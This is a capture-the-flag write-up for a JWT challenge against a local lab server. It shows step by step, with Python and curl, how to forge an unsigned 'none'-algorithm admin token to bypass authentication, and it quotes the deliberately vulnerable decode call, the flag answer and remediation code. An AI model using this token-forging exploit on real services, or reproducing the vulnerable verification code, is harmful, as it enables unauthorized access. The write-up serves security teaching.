# Token Time Travel - Writeup

## Challenge Information
- **Name:** Token Time Travel
- **Category:** Web Security
- **Difficulty:** Intermediate
- **Flag:** `42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}`

## Vulnerability Summary
This challenge exploits a critical JWT (JSON Web Token) vulnerability where the server accepts the "none" algorithm, allowing attackers to bypass signature verification and forge tokens with arbitrary claims.

---

## Step-by-Step Solution

### Step 1: Initial Reconnaissance

Access the challenge at `http://localhost:8088` and observe the web interface. The challenge asks us to:
1. Login to get a token
2. Access the admin endpoint
3. Retrieve the flag

### Step 2: Get Initial Token

Login with any username to get a user token:

```bash
curl -X POST http://localhost:8088/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker"}'
```

Response:
```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImhhY2tlciIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNjk4MDExMjM0LCJleHAiOjE2OTgwMTQ4MzQsIm5iZiI6MTY5ODAxMTIzNH0.Xr4lZQP5vGGN3_example_signature",
  "message": "Welcome hacker! Your token is valid for 1 hour.",
  "hint": "Try to access /api/admin with this token"
}
```

### Step 3: Analyze the Token

Visit https://jwt.io and paste the token, or decode it manually:

```python
import base64
import json

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImhhY2tlciIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNjk4MDExMjM0LCJleHAiOjE2OTgwMTQ4MzQsIm5iZiI6MTY5ODAxMTIzNH0.Xr4lZQP5vGGN3_example"

parts = token.split('.')

# Decode header
header_b64 = parts[0] + '=='  # Add padding
header = json.loads(base64.urlsafe_b64decode(header_b64))
print("Header:", json.dumps(header, indent=2))

# Decode payload
payload_b64 = parts[1] + '=='
payload = json.loads(base64.urlsafe_b64decode(payload_b64))
print("Payload:", json.dumps(payload, indent=2))
```

Output:
```json
Header: {
  "alg": "HS256",
  "typ": "JWT"
}

Payload: {
  "username": "hacker",
  "role": "user",
  "iat": 1698011234,
  "exp": 1698014834,
  "nbf": 1698011234
}
```

### Step 4: Attempt Admin Access (Will Fail)

Try accessing the admin endpoint with the user token:

```bash
curl -X GET http://localhost:8088/api/admin \
  -H "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
```

Response:
```json
{
  "error": "Access denied. Admin role required.",
  "your_role": "user",
  "hint": "You need to be an admin to access this endpoint."
}
```

### Step 5: Research JWT Vulnerabilities

Key findings:
- JWT tokens are signed to prevent tampering
- Some libraries accept "none" algorithm (no signature)
- If we can change the algorithm to "none", we can modify claims without a valid signature

### Step 6: Identify the Vulnerability

Looking at the server code (or testing), we find it accepts multiple algorithms including "none":

```python
decoded = jwt.decode(
    token, 
    SECRET_KEY, 
    algorithms=["HS256", "HS512", "none"],  # VULNERABLE!
    ...
)
```

### Step 7: Craft the Exploit

Create a new token with:
- Algorithm: "none"
- Role: "admin"
- Username: "admin"

#### Method 1: Python Script

```python
import base64
import json

# New header with "none" algorithm
new_header = {
    "alg": "none",
    "typ": "JWT"
}

# New payload with admin privileges
new_payload = {
    "username": "admin",
    "role": "admin",
    "iat": 1698011000,
    "exp": 9999999999,  # Far future (year 2286)
    "nbf": 1698011000
}

# Encode header (Base64URL without padding)
header_json = json.dumps(new_header, separators=(',', ':'))
header_encoded = base64.urlsafe_b64encode(header_json.encode()).rstrip(b'=').decode()

# Encode payload (Base64URL without padding)
payload_json = json.dumps(new_payload, separators=(',', ':'))
payload_encoded = base64.urlsafe_b64encode(payload_json.encode()).rstrip(b'=').decode()

# Create new token (header.payload. - note the trailing dot!)
new_token = f"{header_encoded}.{payload_encoded}."

print("Forged Token:")
print(new_token)
```

Output:
```
Forged Token:
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNjk4MDExMDAwLCJleHAiOjk5OTk5OTk5OTksIm5iZiI6MTY5ODAxMTAwMH0.
```

#### Method 2: Using jwt.io

1. Go to https://jwt.io
2. Paste your original token
3. In the Decoded section:
   - **Header**: Change `"alg": "HS256"` to `"alg": "none"`
   - **Payload**: Change `"role": "user"` to `"role": "admin"`
   - **Payload**: Change `"username"` to `"admin"`
4. Copy the encoded token from the top
5. Add a trailing dot: `<token>.`

### Step 8: Get the Flag

Use the forged token to access the admin endpoint:

```bash
curl -X GET http://localhost:8088/api/admin \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNjk4MDExMDAwLCJleHAiOjk5OTk5OTk5OTksIm5iZiI6MTY5ODAxMTAwMH0."
```

Response:
```json
{
  "flag": "42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}",
  "message": "Congratulations! You've successfully time-traveled to admin access! 🎉",
  "username": "admin",
  "role": "admin"
}
```

🎉 **Flag obtained: `42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}`**

---

## Alternative Approaches

### Approach 1: Weak Secret Brute Force (Red Herring)
The server uses a weak secret ("secret123"), which could theoretically be brute-forced. However, this is much more time-consuming than the "none" algorithm attack.

```bash
# Using jwt_tool
python3 jwt_tool.py <token> -C -d /path/to/wordlist.txt
```

### Approach 2: Algorithm Confusion (More Advanced)
In some cases, you can exploit RS256 to HS256 confusion. This challenge includes a public key endpoint (`/api/pubkey`), but it's a red herring - the "none" algorithm is the intended solution.

---

## Key Concepts Explained

### What is JWT?
JSON Web Tokens (JWT) are a standard for securely transmitting information between parties as JSON objects. They consist of three parts:

1. **Header**: Metadata about the token (algorithm, type)
2. **Payload**: Claims (data about the user)
3. **Signature**: Cryptographic signature to verify authenticity

Format: `base64url(header).base64url(payload).base64url(signature)`

### The "none" Algorithm Vulnerability
The JWT specification includes a "none" algorithm option for unsigned tokens. This should only be used in specific, trusted scenarios. However, some libraries (including older versions of PyJWT) allow this algorithm by default, creating a critical vulnerability:

1. Attacker decodes the JWT
2. Changes "alg" to "none" in header
3. Modifies payload claims (e.g., role: "admin")
4. Removes the signature
5. Server accepts the token without verification

### Base64URL Encoding
JWT uses Base64URL encoding (RFC 4648), which is similar to standard Base64 but:
- Uses `-` instead of `+`
- Uses `_` instead of `/`
- Removes padding `=` characters

This makes tokens URL-safe.

---

## Remediation

### How to Fix This Vulnerability

#### 1. Never Accept "none" Algorithm
```python
# SECURE CODE
decoded = jwt.decode(
    token,
    SECRET_KEY,
    algorithms=["HS256"],  # Only allow specific algorithms
    options={"verify_signature": True}
)
```

#### 2. Validate Algorithm Before Decoding
```python
# SECURE CODE
header = jwt.get_unverified_header(token)
if header.get('alg') not in ['HS256', 'RS256']:
    raise ValueError("Invalid algorithm")
```

#### 3. Use Strong Secrets
```python
# SECURE CODE
import secrets
SECRET_KEY = secrets.token_hex(32)  # 256-bit key
```

#### 4. Implement Additional Checks
```python
# SECURE CODE
@app.route("/api/admin")
def admin():
    token = request.headers.get("Authorization", "").replace("Bearer ", "")
    
    try:
        # Strict verification
        decoded = jwt.decode(
            token,
            SECRET_KEY,
            algorithms=["HS256"],
            options={
                "verify_signature": True,
                "verify_exp": True,
                "require": ["exp", "role", "username"]
            }
        )
        
        # Don't just trust the token - verify against database
        user = db.get_user(decoded["username"])
        if not user or user.role != "admin":
            return jsonify({"error": "Forbidden"}), 403
            
        return jsonify({"flag": FLAG})
        
    except jwt.InvalidTokenError:
        return jsonify({"error": "Invalid token"}), 401
```

---

## Tools Used

1. **curl** - HTTP client for API requests
2. **jwt.io** - Online JWT decoder/encoder
3. **Python** - For token manipulation
4. **base64** - For encoding/decoding

---

## Learning Outcomes

After completing this challenge, you should understand:

✅ JWT structure (header.payload.signature)  
✅ How JWTs are used for authentication  
✅ Base64URL encoding and decoding  
✅ The "none" algorithm vulnerability  
✅ How to manipulate JWT claims  
✅ Why signature verification is critical  
✅ Proper JWT implementation practices  

---

## References

- [RFC 7519 - JSON Web Token](https://tools.ietf.org/html/rfc7519)
- [JWT.io - Official JWT site](https://jwt.io)
- [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [Auth0 - Critical JWT Vulnerabilities](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)
- [CVE-2015-9235 - JWT none algorithm vulnerability](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2015-9235)

---

## Final Thoughts

This challenge demonstrates a real-world vulnerability that has affected many applications. The "none" algorithm attack is simple yet devastating, allowing complete authentication bypass.

Always remember:
- **Never accept the "none" algorithm in production**
- **Use algorithm whitelisting, not blacklisting**
- **Verify tokens thoroughly before trusting claims**
- **Don't rely solely on JWT for authorization - check the database too**

Happy hacking! 🚀
